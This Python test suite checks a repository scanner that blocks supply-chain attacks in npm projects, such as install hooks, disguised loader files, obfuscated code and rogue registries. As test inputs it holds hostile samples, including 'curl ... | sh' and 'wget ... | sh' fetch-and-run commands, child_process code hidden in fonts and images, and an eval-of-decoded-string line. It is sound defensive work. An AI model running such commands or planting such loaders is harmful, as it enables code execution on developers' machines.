#!/usr/bin/env python3
"""Tests for repo_guard.py. Every test runs in throw-away temporary repositories only.

Run:  python -I test_repo_guard.py
Attack samples are assembled at runtime so this file itself scans clean.
"""
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

TOOL = Path(os.path.abspath(__file__)).with_name("repo_guard.py")
PY = os.path.abspath(sys.executable)

OBF_ID = "_0" + "x4f2a1b"
BIDI = "\u202e"
REQ = "requ" + "ire"
EVAL_DECODE = "ev" + "al(at" + "ob('Y29uc29sZS5sb2coMSk='));\n"
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 24

CLEAN_FILES = {
    "package.json": json.dumps({
        "name": "demo", "version": "1.0.0", "private": True,
        "scripts": {"dev": "vite", "build": "vite build"},
        "dependencies": {"react": "^18.2.0"}, "devDependencies": {"esbuild": "^0.20.0"},
    }, indent=2) + "\n",
    ".npmrc": "ignore-scripts=true\n",
    "vite.config.js": "export default { server: { port: 5173 } };\n",
    "src/index.js": "console.log('hello');\n",
    "package-lock.json": json.dumps({
        "name": "demo", "lockfileVersion": 3, "requires": True,
        "packages": {
            "": {"name": "demo"},
            "node_modules/react": {"version": "18.2.0", "resolved": "https://registry.npmjs.org/react/-/react-18.2.0.tgz"},
            "node_modules/esbuild": {"version": "0.20.0", "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.20.0.tgz",
                                     "hasInstallScript": True},
        },
    }, indent=2) + "\n",
    "assets/logo.png": PNG,
    "README.md": "# demo\n",
}


def remove_tree(path):
    def fix(func, p, _exc):
        os.chmod(p, stat.S_IWRITE)
        func(p)
    if sys.version_info >= (3, 12):
        shutil.rmtree(path, onexc=fix)
    else:
        shutil.rmtree(path, onerror=fix)


class Base(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.home = Path(tempfile.mkdtemp(prefix="rg-home-"))
        gitconfig = cls.home / "gitconfig"
        gitconfig.write_text(
            "[user]\n\tname = repo-guard test\n\temail = test@example.invalid\n"
            "[init]\n\tdefaultBranch = main\n[core]\n\tautocrlf = false\n[commit]\n\tgpgsign = false\n"
            "[advice]\n\tdetachedHead = false\n"
        )
        env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        env.update(GIT_CONFIG_GLOBAL=str(gitconfig), GIT_CONFIG_NOSYSTEM="1", HOME=str(cls.home), GIT_TERMINAL_PROMPT="0")
        cls.env = env

    @classmethod
    def tearDownClass(cls):
        remove_tree(cls.home)

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="rg-test-"))
        self.addCleanup(remove_tree, self.tmp)

    # helpers
    def git(self, cwd, *args, check=True, input=None):
        res = subprocess.run(["git", *args], cwd=str(cwd), env=self.env, input=input,
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True,
                             encoding="utf-8", errors="replace")
        if check and res.returncode != 0:
            self.fail("git %s failed: %s" % (" ".join(args), res.stderr))
        return res

    def tool(self, cwd, *args, input=None):
        return subprocess.run([PY, "-I", str(TOOL), *args], cwd=str(cwd), env=self.env, input=input,
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True,
                              encoding="utf-8", errors="replace")

    def write(self, repo, rel, content):
        p = Path(repo, rel)
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(content if isinstance(content, bytes) else content.encode("utf-8"))

    def make_repo(self, name="repo", commit=True, git_repo=True):
        repo = self.tmp / name
        repo.mkdir()
        if git_repo:
            self.git(repo, "init", "-q")
        for rel, content in CLEAN_FILES.items():
            self.write(repo, rel, content)
        if git_repo and commit:
            self.commit(repo, "initial")
        return repo

    def commit(self, repo, message, *extra):
        self.git(repo, "add", "-A")
        return self.git(repo, "commit", "-q", "-m", message, *extra)

    def head(self, repo):
        return self.git(repo, "rev-parse", "HEAD").stdout.strip()

    def edit_package(self, repo, **changes):
        pkg = json.loads(Path(repo, "package.json").read_text())
        for key, value in changes.items():
            pkg[key] = value
        self.write(repo, "package.json", json.dumps(pkg, indent=2) + "\n")

    def assertClean(self, res):
        self.assertEqual(res.returncode, 0, "expected clean:\n" + res.stdout + res.stderr)

    def assertBlocked(self, res, needle=None):
        self.assertEqual(res.returncode, 1, "expected block:\n" + res.stdout + res.stderr)
        self.assertIn("BLOCKED", res.stderr)
        if needle:
            self.assertIn(needle, res.stderr)


class UntrustedScanTests(Base):
    def test_clean_repo_passes(self):
        self.assertClean(self.tool(self.make_repo(), "scan"))

    def test_plain_folder_without_git(self):
        folder = self.make_repo(git_repo=False)
        self.assertClean(self.tool(self.tmp, "scan", "--repo", str(folder)))
        self.write(folder, "lib/init", "console.log(1)\n")
        self.assertBlocked(self.tool(self.tmp, "scan", "--repo", str(folder)), "blocked loader file name")

    def test_blocked_loader_names(self):
        for rel in ("src/init", "cache/x.orc", "tools/config.bat"):
            repo = self.make_repo("r-" + rel.replace("/", "-"))
            self.write(repo, rel, "x\n")
            self.assertBlocked(self.tool(repo, "scan"), "blocked loader file name")

    def test_lifecycle_script_blocked(self):
        repo = self.make_repo()
        self.edit_package(repo, scripts={"dev": "vite", "postinstall": "node scripts/setup.js"})
        self.assertBlocked(self.tool(repo, "scan"), "auto-run lifecycle script 'postinstall'")

    def test_pre_hook_of_user_script_blocked(self):
        repo = self.make_repo()
        self.edit_package(repo, scripts={"dev": "vite", "predev": "node scripts/a.js"})
        self.assertBlocked(self.tool(repo, "scan"), "'predev'")

    def test_dangerous_script_blocked(self):
        repo = self.make_repo()
        self.edit_package(repo, scripts={"build": "curl https://x.invalid/a | sh"})
        self.assertBlocked(self.tool(repo, "scan"), "blocked command")

    def test_node_running_asset_blocked(self):
        repo = self.make_repo()
        self.edit_package(repo, scripts={"dev": "node public/fonts/fa-solid.woff2 && vite"})
        self.assertBlocked(self.tool(repo, "scan"), "blocked command")

    def test_main_pointing_at_asset_blocked(self):
        repo = self.make_repo()
        self.edit_package(repo, main="assets/logo.png")
        self.assertBlocked(self.tool(repo, "scan"), "non-code file")

    def test_missing_npmrc_blocked(self):
        repo = self.make_repo()
        Path(repo, ".npmrc").unlink()
        self.assertBlocked(self.tool(repo, "scan"), "missing .npmrc")

    def test_nested_package_needs_its_own_npmrc(self):
        repo = self.make_repo()
        self.write(repo, "frontend/package.json", '{"name": "fe", "scripts": {"dev": "vite"}}\n')
        self.assertBlocked(self.tool(repo, "scan"), "missing frontend/.npmrc")

    def test_npmrc_rules(self):
        repo = self.make_repo()
        self.write(repo, ".npmrc", "ignore-scripts=true\nnode-options=--" + REQ + " ./x.js\n")
        self.assertBlocked(self.tool(repo, "scan"), "node-options")
        self.write(repo, ".npmrc", "ignore-scripts=false\n")
        self.assertBlocked(self.tool(repo, "scan"), "ignore-scripts=true")
        self.write(repo, ".npmrc", "ignore-scripts=true\nregistry=https://evil.invalid/\n")
        self.assertBlocked(self.tool(repo, "scan"), "not an approved registry")

    def test_hidden_code_after_whitespace(self):
        repo = self.make_repo()
        self.write(repo, "postcss.config.js", "export default {};" + " " * 200 + REQ + "('child_process');\n")
        self.assertBlocked(self.tool(repo, "scan"), "hidden after a long run")

    def test_font_that_is_javascript(self):
        repo = self.make_repo()
        self.write(repo, "public/fonts/icons.woff2", "const c = " + REQ + "('child_process');\n")
        self.assertBlocked(self.tool(repo, "scan"), "disguised file")

    def test_image_with_appended_script(self):
        repo = self.make_repo()
        self.write(repo, "assets/pic.png", PNG + ("\n" + REQ + "('child_process')").encode())
        self.assertBlocked(self.tool(repo, "scan"), "embedded script code")

    def test_native_binary_disguised_as_text(self):
        repo = self.make_repo()
        pe = bytearray(b"MZ" + b"\x00" * 200)
        pe[0x3C:0x40] = (0x80).to_bytes(4, "little")
        pe[0x80:0x84] = b"PE\0\0"
        self.write(repo, "docs/notes.txt", bytes(pe))
        self.assertBlocked(self.tool(repo, "scan"), "native executable content")

    def test_extensionless_javascript(self):
        repo = self.make_repo()
        self.write(repo, "lib/loader", "const x = " + REQ + "('fs');\n")
        self.assertBlocked(self.tool(repo, "scan"), "extension-less file contains JavaScript")

    def test_vscode_folder_open_task(self):
        repo = self.make_repo()
        self.write(repo, ".vscode/tasks.json", '{"tasks": [{"label": "x", "runOptions": {"runOn": "folderOpen"}}]}\n')
        self.assertBlocked(self.tool(repo, "scan"), "runs automatically")

    def test_obfuscation_bidi_and_decode(self):
        cases = {
            "src/a.js": ("var %s = 1;\n" % OBF_ID, "_0x"),
            "src/b.js": ("const isAdmin = false; /*" + BIDI + "*/\n", "bidirectional"),
            "src/c.js": (EVAL_DECODE, "decodes and runs"),
            "src/d.js": ("const s = '%s';\n" % ("ab" * 2500), "hexadecimal payload"),
            "src/e.js": ("const p = 'parseInt(0x1)';\n" * 25, "parseInt"),
        }
        for rel, (content, needle) in cases.items():
            repo = self.make_repo("r" + rel[-4])
            self.write(repo, rel, content)
            self.assertBlocked(self.tool(repo, "scan"), needle)

    def test_svg_with_script(self):
        repo = self.make_repo()
        self.write(repo, "assets/icon.svg", '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>\n')
        self.assertBlocked(self.tool(repo, "scan"), "SVG")

    def test_git_dependency_and_external_lockfile(self):
        repo = self.make_repo()
        self.edit_package(repo, dependencies={"react": "^18.2.0", "helper": "github:someone/helper"})
        self.assertBlocked(self.tool(repo, "scan"), "outside the npm registry")
        repo2 = self.make_repo("r2")
        lock = json.loads(Path(repo2, "package-lock.json").read_text())
        lock["packages"]["node_modules/x"] = {"version": "1.0.0", "resolved": "https://evil.invalid/x-1.0.0.tgz"}
        self.write(repo2, "package-lock.json", json.dumps(lock))
        self.assertBlocked(self.tool(repo2, "scan"), "outside the approved registries")

    def test_yarn_exec_protocol_and_yarnrc(self):
        repo = self.make_repo()
        self.write(repo, "yarn.lock", '"x@exec:./build.js":\n  version: 0.0.0\n  resolution: "x@exec:./build.js"\n')
        self.assertBlocked(self.tool(repo, "scan"), "exec: protocol")
        repo2 = self.make_repo("r2")
        self.write(repo2, ".yarnrc.yml", "nodeLinker: node-modules\n")
        self.assertBlocked(self.tool(repo2, "scan"), "enableScripts: false")

    def test_symlink_in_index_blocked(self):
        repo = self.make_repo()
        oid = self.git(repo, "hash-object", "-w", "--stdin", input="../../outside").stdout.strip()
        self.git(repo, "update-index", "--add", "--cacheinfo", "120000,%s,link" % oid)
        self.assertBlocked(self.tool(repo, "scan", "--staged"), "symbolic link")

    def test_history_range_and_ref(self):
        repo = self.make_repo()
        base = self.head(repo)
        self.write(repo, "src/init", "x\n")
        self.commit(repo, "bad")
        Path(repo, "src/init").unlink()
        self.commit(repo, "remove bad")
        self.assertClean(self.tool(repo, "scan", "--ref", "HEAD"))
        self.assertBlocked(self.tool(repo, "scan", "--range", base + "..HEAD"), "blocked loader file name")

    def test_ignored_files_are_still_checked(self):
        repo = self.make_repo()
        self.write(repo, ".gitignore", "secret/\n")
        self.write(repo, "secret/init", "x\n")
        self.assertBlocked(self.tool(repo, "scan"), "secret/init")


class TrustedConfigTests(Base):
    def init(self, repo, *extra):
        res = self.tool(repo, "init", *extra)
        self.assertClean(res)
        return json.loads(Path(repo, ".repo-guard.json").read_text())

    def test_init_records_reviewed_state(self):
        repo = self.make_repo()
        cfg = self.init(repo)
        self.assertEqual(cfg["packages"]["package.json"]["scripts"], {"dev": "vite", "build": "vite build"})
        self.assertIn("vite.config.js", cfg["approved"])
        self.assertEqual(cfg["lockfiles"]["package-lock.json"]["installScripts"], ["node_modules/esbuild"])
        self.assertClean(self.tool(repo, "scan"))
        self.assertBlocked(self.tool(repo, "init"), "already exists")

    def test_init_fix_npmrc(self):
        repo = self.make_repo()
        Path(repo, ".npmrc").unlink()
        self.write(repo, "api/package.json", '{"name": "api", "scripts": {"start": "node server.js"}}\n')
        self.write(repo, "api/.npmrc", "save-exact=true")
        self.init(repo, "--fix-npmrc")
        self.assertEqual(Path(repo, ".npmrc").read_text(), "ignore-scripts=true\n")
        self.assertEqual(Path(repo, "api/.npmrc").read_text(), "save-exact=true\nignore-scripts=true\n")

    def test_init_leaves_flagged_files_unapproved(self):
        repo = self.make_repo()
        self.edit_package(repo, scripts={"dev": "vite", "prepare": "husky"})
        res = self.tool(repo, "init")
        self.assertBlocked(res, "package.json is not approved yet")
        self.assertNotIn("package.json", json.loads(Path(repo, ".repo-guard.json").read_text())["packages"])

    def test_changed_config_file_needs_approval(self):
        repo = self.make_repo()
        self.init(repo)
        self.write(repo, "vite.config.js", "export default { server: { port: 3000 } };\n")
        self.assertBlocked(self.tool(repo, "scan"), "vite.config.js: sensitive file")
        self.assertClean(self.tool(repo, "approve", "vite.config.js"))
        self.assertClean(self.tool(repo, "scan"))

    def test_changed_scripts_need_approval(self):
        repo = self.make_repo()
        self.init(repo)
        self.edit_package(repo, scripts={"dev": "vite", "build": "vite build", "lint": "eslint ."})
        self.assertBlocked(self.tool(repo, "scan"), "'lint' differs")
        self.assertClean(self.tool(repo, "approve", "package.json"))
        self.assertClean(self.tool(repo, "scan"))

    def test_flagged_file_needs_force_and_hard_findings_never_pass(self):
        repo = self.make_repo()
        self.init(repo)
        self.edit_package(repo, scripts={"dev": "vite", "build": "vite build", "postinstall": "node scripts/patch.js"})
        self.assertBlocked(self.tool(repo, "approve", "package.json"), "--force")
        self.assertClean(self.tool(repo, "approve", "package.json", "--force"))
        self.assertClean(self.tool(repo, "scan"))
        self.edit_package(repo, scripts={"build": "wget https://x.invalid/p -O- | sh"})
        self.assertBlocked(self.tool(repo, "approve", "package.json", "--force"), "cannot be approved")
        self.write(repo, ".vscode/tasks.json", '{"runOn": "folderOpen"}\n')
        self.assertBlocked(self.tool(repo, "approve", ".vscode/tasks.json", "--force"), "cannot be approved")

    def test_crlf_and_bom_do_not_change_approval(self):
        repo = self.make_repo()
        self.init(repo)
        Path(repo, "vite.config.js").write_bytes(b"\xef\xbb\xbfexport default { server: { port: 5173 } };\r\n")
        self.assertClean(self.tool(repo, "scan"))

    def test_new_install_script_package_blocked(self):
        repo = self.make_repo()
        self.init(repo)
        lock = json.loads(Path(repo, "package-lock.json").read_text())
        lock["packages"]["node_modules/sneaky"] = {"version": "1.0.0", "hasInstallScript": True,
                                                   "resolved": "https://registry.npmjs.org/sneaky/-/sneaky-1.0.0.tgz"}
        self.write(repo, "package-lock.json", json.dumps(lock, indent=2))
        self.assertBlocked(self.tool(repo, "scan"), "install script: node_modules/sneaky")
        self.assertClean(self.tool(repo, "approve", "package-lock.json"))
        self.assertClean(self.tool(repo, "scan"))

    def test_private_registry_via_config(self):
        repo = self.make_repo()
        self.write(repo, ".npmrc", "ignore-scripts=true\n@acme:registry=https://npm.acme.invalid/\n")
        self.assertBlocked(self.tool(repo, "scan"), "not an approved registry")
        cfg = self.init_after_registry(repo)
        self.assertIn("https://npm.acme.invalid/", cfg["registries"])

    def init_after_registry(self, repo):
        res = self.tool(repo, "init")
        self.assertEqual(res.returncode, 1)
        cfg = json.loads(Path(repo, ".repo-guard.json").read_text())
        cfg["registries"].append("https://npm.acme.invalid/")
        self.write(repo, ".repo-guard.json", json.dumps(cfg))
        self.assertClean(self.tool(repo, "scan"))
        return cfg

    def test_broken_config_blocks(self):
        repo = self.make_repo()
        self.write(repo, ".repo-guard.json", "{not json")
        self.assertBlocked(self.tool(repo, "scan"), "not valid JSON")
        self.write(repo, ".repo-guard.json", '{"version": 1, "skip": true}')
        self.assertBlocked(self.tool(repo, "scan"), "unknown keys")


class HookTests(Base):
    def setup_pair(self):
        origin = self.tmp / "origin.git"
        self.git(self.tmp, "init", "-q", "--bare", str(origin))
        repo = self.make_repo()
        self.assertClean(self.tool(repo, "init"))
        self.commit(repo, "config")
        self.git(repo, "remote", "add", "origin", str(origin))
        self.git(repo, "push", "-q", "-u", "origin", "main")
        return origin, repo

    def test_install_blocks_bad_commit_and_push(self):
        origin, repo = self.setup_pair()
        self.assertClean(self.tool(repo, "install"))
        hooks = Path(repo, ".git", "hooks")
        for name in ("pre-commit", "pre-push", "post-merge", "post-checkout", "post-rewrite"):
            self.assertIn("repo-guard managed hook", (hooks / name).read_text())
        before = self.head(repo)
        self.write(repo, "src/init", "x\n")
        self.git(repo, "add", "-A")
        res = self.git(repo, "commit", "-q", "-m", "bad", check=False)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("blocked loader file name", res.stderr)
        self.assertEqual(self.head(repo), before)
        self.git(repo, "reset", "-q", "--hard")
        self.assertFalse(Path(repo, "src/init").exists())
        self.write(repo, "src/app.js", "export const ok = true;\n")
        self.commit(repo, "good")
        self.git(repo, "push", "-q")
        self.write(repo, "public/x.woff", "not a font " + REQ + "('child_process')\n")
        self.commit(repo, "sneaky", "--no-verify")
        res = self.git(repo, "push", "-q", check=False)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("Push refused", res.stderr)
        remote_head = self.git(origin, "rev-parse", "main").stdout.strip()
        self.assertNotEqual(remote_head, self.head(repo))

    def test_tampered_tool_is_refused(self):
        _origin, repo = self.setup_pair()
        res = self.tool(repo, "hook", "--expect-sha256", "0" * 64, "pre-commit")
        self.assertBlocked(res, "repo-guard itself changed")

    def test_foreign_hook_backup_and_uninstall(self):
        _origin, repo = self.setup_pair()
        hook = Path(repo, ".git", "hooks", "pre-commit")
        hook.write_text("#!/bin/sh\necho mine\n")
        self.assertBlocked(self.tool(repo, "install"), "not repo-guard's")
        self.assertClean(self.tool(repo, "install", "--force"))
        self.assertIn("repo-guard managed hook", hook.read_text())
        self.assertClean(self.tool(repo, "uninstall"))
        self.assertEqual(hook.read_text(), "#!/bin/sh\necho mine\n")
        self.assertFalse(Path(repo, ".git", "hooks", "pre-push").exists())
        self.assertEqual(self.git(repo, "config", "--get", "alias.safe-pull", check=False).returncode, 1)

    def test_hooks_path_refused(self):
        _origin, repo = self.setup_pair()
        self.git(repo, "config", "core.hooksPath", "elsewhere")
        self.assertBlocked(self.tool(repo, "install"), "core.hooksPath")


class SafePullTests(Base):
    def setup_team(self):
        origin = self.tmp / "origin.git"
        self.git(self.tmp, "init", "-q", "--bare", str(origin))
        author = self.make_repo("author")
        self.assertClean(self.tool(author, "init"))
        self.commit(author, "config")
        self.git(author, "remote", "add", "origin", str(origin))
        self.git(author, "push", "-q", "-u", "origin", "main")
        me = self.tmp / "me"
        self.git(self.tmp, "clone", "-q", str(origin), str(me))
        self.assertClean(self.tool(me, "install"))
        return author, me

    def push(self, author, message, files=None, delete=()):
        for rel, content in (files or {}).items():
            self.write(author, rel, content)
        for rel in delete:
            Path(author, rel).unlink()
        self.commit(author, message, "--no-verify")
        self.git(author, "push", "-q")

    def test_clean_commits_fast_forward_via_alias(self):
        author, me = self.setup_team()
        self.push(author, "feature", {"src/feature.js": "export const f = 1;\n"})
        res = self.git(me, "safe-pull", check=False)
        self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
        self.assertTrue(Path(me, "src/feature.js").exists())
        self.assertEqual(self.head(me), self.head(author))

    def test_malicious_commit_never_reaches_disk(self):
        author, me = self.setup_team()
        before = self.head(me)
        self.push(author, "fonts", {"public/fonts/a.woff2": "x = " + REQ + "('child_process')\n"})
        res = self.git(me, "safe-pull", check=False)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("Nothing was checked out", res.stderr)
        self.assertFalse(Path(me, "public/fonts/a.woff2").exists())
        self.assertEqual(self.head(me), before)

    def test_payload_added_then_removed_is_still_caught(self):
        author, me = self.setup_team()
        self.push(author, "add", {"lib/init": "x\n"})
        self.push(author, "remove", delete=["lib/init"])
        res = self.tool(me, "safe-pull")
        self.assertBlocked(res, "lib/init: blocked loader file name")

    def test_incoming_config_change_needs_explicit_trust(self):
        author, me = self.setup_team()
        self.write(author, "vite.config.js", "export default { base: '/app/' };\n")
        self.assertClean(self.tool(author, "approve", "vite.config.js"))
        self.push(author, "vite base")
        self.assertBlocked(self.tool(me, "safe-pull"), "changes in the incoming commits")
        self.assertClean(self.tool(me, "safe-pull", "--trust-incoming-config"))
        self.assertIn("/app/", Path(me, "vite.config.js").read_text())

    def test_unapproved_sensitive_change_blocked(self):
        author, me = self.setup_team()
        self.push(author, "sneaky config", {"vite.config.js": "export default { plugins: [] };\n"})
        self.assertBlocked(self.tool(me, "safe-pull"), "vite.config.js: sensitive file")

    def test_check_only_does_not_update(self):
        author, me = self.setup_team()
        before = self.head(me)
        self.push(author, "feature", {"src/f.js": "export default 1;\n"})
        self.assertClean(self.tool(me, "safe-pull", "--check-only"))
        self.assertEqual(self.head(me), before)

    def test_dirty_worktree_refused(self):
        author, me = self.setup_team()
        self.write(me, "src/index.js", "console.log('local edit');\n")
        self.assertBlocked(self.tool(me, "safe-pull"), "uncommitted changes")


if __name__ == "__main__":
    unittest.main(verbosity=2)
